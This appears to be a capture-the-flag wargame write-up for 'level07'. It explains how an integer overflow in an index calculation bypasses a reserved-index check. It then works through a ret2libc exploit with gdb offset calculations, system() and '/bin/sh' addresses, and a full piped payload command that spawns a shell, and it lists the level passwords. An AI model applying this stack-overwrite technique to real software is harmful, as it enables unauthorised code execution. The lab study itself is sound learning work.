## Access for level07
```
GbcPDRgsFK77LNnnuh7QyFYA2942Gp8yKj9KrWD8
```

## Explanation
The program allows us to store a 4-byte integer at any position on the stack using an index — both the integer and the index are provided by the user.

However, certain indices and values are reserved and trigger the condition `if ((index % 3) == 0 || (number >> 24) == 0xb7)`, which are reserved for wil.

It appears that we can overwrite the return address and redirect the program’s flow to `shellcode`. Since the program clears the environment and arguments (`env and argv`), we cannot store `shellcode` there. However, we can still perform a `ret2libc` attack, or use the `store` command to write directly to the stack.

To write to an index that is a multiple of 3 (which is normally restricted) as explained, we can exploit the fact that he index is shifted left by 2 `(shl eax, 0x2)` (aka multiplied by 4). By carefully choosing a large value, we can cause an integer overflow so that a non-multiple of 3 effectively points to a multiple-of-3 index.

```
A = B + 2^32
4N - 2^32 = Index = 4X
N = (4X + 2^32) / 4
```

## Exploitation using Ret2Libc

### RET offset index

```
size of stack: 0x1d0 (464)
start of buffer: esp+0x24 (36)
four pushed registers (16)
alignment to 16 bytes, removed 12 bytes

offset = 464-36+16+12 = 456
index = 456/4 = 114

-------

Using gdb we can obtain the address of the buffer `print /x $esp+0x24` (0xffffd454) move forward until the ret instruction and check the address of esp `x/12wx $esp` esp=0xffffd61c
0xffffd61c-0xffffd454 = 1c8 = 456
```

### System address and /bin/sh

```
print system
find __libc_start_main, +999999999, "/bin/sh"

system: 0xf7e6aed0 = 4159090384 -> it will be stored at offset 114
/bin/sh: 0xf7f897ec = 4160264172 -> it will be stored at offset 116

N = (4 * 114 + 2^32) / 4 = 1073741938
114 -> 1073741938
```

### Payload
```
(printf 'store\n4159090384\n1073741938\nstore\n4160264172\n116\nquit\n'; cat) | ./level07
```

## Flag for level08
```
Level Pass: 7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```
